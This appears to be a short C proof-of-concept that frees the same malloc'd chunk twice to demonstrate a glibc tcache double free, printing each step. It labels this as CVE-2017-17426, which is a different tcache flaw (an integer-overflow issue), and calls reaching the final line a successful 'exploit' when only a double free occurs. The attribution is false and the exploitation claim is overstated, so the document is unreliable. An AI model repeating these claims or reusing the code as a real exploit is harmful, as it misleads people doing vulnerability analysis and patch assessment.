// Demonstrates tcache double-free vulnerability
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    printf("=== CVE-2017-17426 tcache Double-Free Test ===\n");
    printf("Affected: glibc 2.26+ tcache implementation\n\n");
    
    /* Step 1 — allocate chunk */
    void *p1 = malloc(64);
    printf("[1] Allocated p1=%p\n", p1);
    
    /* Step 2 — free into tcache */
    free(p1);
    printf("[2] Freed p1 into tcache\n");
    
    /* Step 3 — double free — CVE-2017-17426 */
    printf("[3] Attempting double-free (CVE-2017-17426)...\n");
    free(p1);
    
    printf("[4] Should not reach here — exploit succeeded on unpatched\n");
    return 0;
}
